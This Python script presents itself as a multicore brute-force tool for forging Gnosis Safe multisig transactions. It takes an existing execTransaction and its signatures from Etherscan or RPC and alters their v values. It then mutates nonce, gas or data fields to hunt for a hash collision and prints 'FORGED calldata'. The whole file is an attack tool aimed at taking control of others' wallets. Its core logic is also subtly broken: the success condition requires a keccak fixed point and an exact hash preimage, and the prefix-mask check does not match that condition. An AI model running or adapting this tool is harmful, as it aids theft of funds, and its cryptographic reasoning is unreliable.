#!/usr/bin/env python3
"""
safe_doublehash_collision_fast.py  (shared-counter edition)
===========================================================
• Multicore, NEON-accelerated brute-force for Gnosis-Safe double-hash collisions
• Global tqdm progress bar via a shared atomic counter (mp.Value)
• Early exit as soon as ANY worker finds a full 32-byte collision

Install first:
  brew install libgmp
  pip install pycryptodome eth-utils eth-abi tqdm requests
"""

import os, sys, re, argparse, getpass, time, requests, multiprocessing as mp
from typing import List, Tuple, Dict
from tqdm import tqdm
from eth_utils import keccak, encode_hex, to_int
from eth_abi import encode as abi_encode, decode as abi_decode
from Crypto.Hash import keccak as keccak_fast  # PyCryptodome aarch64 implementation

# ─────────────────────────────────── constants ──────────────────────────────────
PREFIX_EIP712 = b"\x19\x01"
PREFIX_EIP191 = bytes.fromhex("19457468657265756d205369676e6564204d6573736167653a0a3332")
SAFE_TX_TYPEHASH = bytes.fromhex("bb8310d486368db6bd6f849402fdd73ad53d316b5a4b2644ad6efe0f941286d8")

EXEC_SIG = (
    "execTransaction(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address,bytes)"
)
EXEC_SEL = keccak(EXEC_SIG.encode())[:4]

ABI_TYPES = [
    "address", "uint256", "bytes", "uint8",
    "uint256", "uint256", "uint256",
    "address", "address", "bytes"
]

# ─────────────────────────────── fast Keccak wrapper ───────────────────────────
def k256(buf: bytes) -> bytes:
    h = keccak_fast.new(digest_bits=256)
    h.update(buf)
    return h.digest()

# ────────────────────────────── helper functions ───────────────────────────────
HEX_WS = re.compile(r"\s+")
def b(hexstr: str) -> bytes:
    hexstr = HEX_WS.sub("", hexstr or "")
    if hexstr.startswith("0x"): hexstr = hexstr[2:]
    if len(hexstr) % 2: hexstr = "0" + hexstr
    return bytes.fromhex(hexstr)

def domain32(h: str) -> bytes:
    d = b(h)
    return d.rjust(32, b"\x00")[-32:]

def encode_struct(tx: Dict) -> bytes:
    return abi_encode(
        ["bytes32","address","uint256","bytes32","uint8",
         "uint256","uint256","uint256","address","address","uint256"],
        [SAFE_TX_TYPEHASH, tx["to"], tx["value"], k256(tx["data"]), tx["operation"],
         tx["safeTxGas"], tx["baseGas"], tx["gasPrice"],
         tx["gasToken"], tx["refundReceiver"], tx["nonce"]]
    )

def compute_hashes(tx: Dict, dom: bytes):
    safe = k256(encode_struct(tx))
    data = PREFIX_EIP712 + dom + safe
    return safe, data, k256(data)          # safeTxHash, txHashData, txHash_L

def mutated_digest(L: bytes) -> bytes:
    return k256(PREFIX_EIP191 + L)

def patch_v(sig: bytes) -> bytes:
    sig = bytearray(sig)
    for i in range(0, len(sig), 65):
        if sig[i+64] in (27, 28): sig[i+64] += 4
    return bytes(sig)

def load_sigs(inp: str) -> bytes:
    raw = inp if inp else getpass.getpass("Signatures (0x…): ").strip()
    if not raw.startswith("0x"): raw = "0x" + raw
    sig = b(raw)
    if len(sig) % 65:
        sys.exit("✗ Signature blob length must be a multiple of 65")
    return sig

# ───────────────────── rpc / etherscan helpers ──────────────────────
def fetch_tx_json(txid: str, via_es: bool):
    if via_es:
        key = os.getenv("ETHERSCAN_API_KEY") or sys.exit("Need ETHERSCAN_API_KEY")
        url = ("https://api.etherscan.io/api?module=proxy&action=eth_getTransactionByHash"
               f"&txhash={txid}&apikey={key}")
        return requests.get(url, timeout=15).json()["result"]
    rpc = os.getenv("RPC_MAINNET") or sys.exit("Need RPC_MAINNET env var")
    payload = {"jsonrpc":"2.0","id":1,"method":"eth_getTransactionByHash","params":[txid]}
    return requests.post(rpc, json=payload, timeout=15).json()["result"]

def decode_exec(inp_hex: str) -> Dict:
    data = b(inp_hex)
    if data[:4] != EXEC_SEL: sys.exit("Provided tx is not execTransaction")
    vals = abi_decode(ABI_TYPES, data[4:])
    keys = ["to","value","data","operation","safeTxGas","baseGas","gasPrice",
            "gasToken","refundReceiver","signatures"]
    return dict(zip(keys, vals))

# ───────────────────── mutation helpers ─────────────────────
def parse_mutables(lst: List[str]) -> List[Tuple[str,int,int]]:
    out=[]
    for spec in lst:
        if spec=="nonce": out.append(("nonce",0,4))
        else:
            fld,off,ln = spec.split(":"); out.append((fld,int(off),int(ln)))
    return out

def apply_mut(tx: Dict, spec, ctr: int, data_buf: bytearray):
    for fld, off, ln in spec:
        if fld=="nonce":
            tx["nonce"]=ctr
        elif fld in ("safeTxGas","baseGas"):
            mask=(1<<(ln*8))-1
            tx[fld] = (tx[fld] & ~mask) | (ctr & mask)
        elif fld=="data":
            data_buf[off:off+ln] = ctr.to_bytes(ln, "little")
            tx["data"] = bytes(data_buf)

# ─────────────────── worker process ─────────────────────
def worker(idx:int, step:int, base:Dict, dom:bytes, spec, mask_val:int,
           target:bytes, sig_bytes:bytes, max_it:int,
           shared_ctr: mp.Value, out_q: mp.Queue):

    data_buf = bytearray(base["data"])
    tx = base.copy()

    for ctr in range(idx, max_it, step):
        apply_mut(tx, spec, ctr, data_buf)
        _, _, L = compute_hashes(tx, dom)
        M = mutated_digest(L)

        # update shared counter every iteration
        with shared_ctr.get_lock():
            shared_ctr.value += 1

        if (to_int(M) & mask_val) != mask_val:
            continue
        if M != target or L != target:
            continue

        calldata = EXEC_SEL + abi_encode(ABI_TYPES, [
            tx['to'], tx['value'], tx['data'], tx['operation'],
            tx['safeTxGas'], tx['baseGas'], tx['gasPrice'],
            tx['gasToken'], tx['refundReceiver'], sig_bytes
        ])
        out_q.put((ctr, encode_hex(M), calldata))
        return

# ────────────────────── CLI & main ──────────────────────
def cli():
    p=argparse.ArgumentParser()
    p.add_argument("--tx-id","-t")
    p.add_argument("--etherscan",action="store_true")
    p.add_argument("--domain",required=True)
    p.add_argument("--target")
    p.add_argument("--prefixbits",type=int,default=48)
    p.add_argument("--mut",action="append",default=["nonce"])
    p.add_argument("--max-tries",type=int,default=1<<32)
    p.add_argument("--workers",type=int,default=mp.cpu_count())
    p.add_argument("--refresh",type=float,default=0.25,
                   help="progress bar refresh (s)")
    p.add_argument("--sigs")
    # manual tx flags
    p.add_argument("--to"); p.add_argument("--value",type=int); p.add_argument("--data")
    p.add_argument("--operation",type=int); p.add_argument("--safeTxGas",type=int)
    p.add_argument("--baseGas",type=int); p.add_argument("--gasPrice",type=int)
    p.add_argument("--gasToken"); p.add_argument("--refundReceiver")
    return p.parse_args()

def main():
    args=cli()

    # ------------- prepare tx & sigs -----------------
    if args.tx_id:
        j=fetch_tx_json(args.tx_id,args.etherscan)
        dec=decode_exec(j["input"])
        sig_bytes=patch_v(dec.pop("signatures"))
        base_tx=dict(**dec,nonce=int(j["nonce"],16))
    else:
        sig_bytes=patch_v(load_sigs(args.sigs))
        req=[args.to,args.value,args.data,args.operation,args.safeTxGas,
             args.baseGas,args.gasPrice,args.gasToken,args.refundReceiver]
        if any(v is None for v in req):
            sys.exit("Manual mode: missing --to/--value/… flags")
        base_tx=dict(
            to=b(args.to), value=args.value, data=b(args.data), operation=args.operation,
            safeTxGas=args.safeTxGas, baseGas=args.baseGas, gasPrice=args.gasPrice,
            gasToken=b(args.gasToken), refundReceiver=b(args.refundReceiver), nonce=0
        )

    dom = domain32(args.domain)
    safeTxHash, _, txHash_L = compute_hashes(base_tx, dom)

    if args.target and b(args.target)!=txHash_L:
        print(f"[!] supplied --target ignored; using computed {encode_hex(txHash_L)}")
    target_digest = txHash_L
    print(f"[i] target digest = {encode_hex(target_digest)}")

    mask_val = to_int(target_digest) & ((1<<args.prefixbits)-1)
    mut_spec = parse_mutables(args.mut)

    cores = max(1, min(args.workers, mp.cpu_count()))
    print(f"[i] launching {cores} worker(s)…")

    shared_ctr = mp.Value('Q', 0)
    q = mp.Queue()
    procs=[]
    for idx in range(cores):
        p = mp.Process(target=worker,
                       args=(idx, cores, base_tx, dom, mut_spec,
                             mask_val, target_digest, sig_bytes,
                             args.max_tries, shared_ctr, q))
        p.start(); procs.append(p)

    # parent-side progress bar
    with tqdm(total=args.max_tries, unit="hash", smoothing=0.1,
              desc="search", leave=True) as bar:
        while True:
            if not q.empty(): break
            time.sleep(args.refresh)
            # update bar to shared counter
            bar.update(shared_ctr.value - bar.n)

    ctr, mut_hex, calldata = q.get()
    for p in procs: p.terminate()

    print("\n=== VALID COLLISION FOUND ===")
    print("counter       :", ctr)
    print("mutatedDigest :", mut_hex)
    print("safeTxHash    :", encode_hex(safeTxHash))
    print("\nFORGED calldata:\n", encode_hex(calldata))

# entry
if __name__ == "__main__":
    mp.freeze_support()
    main()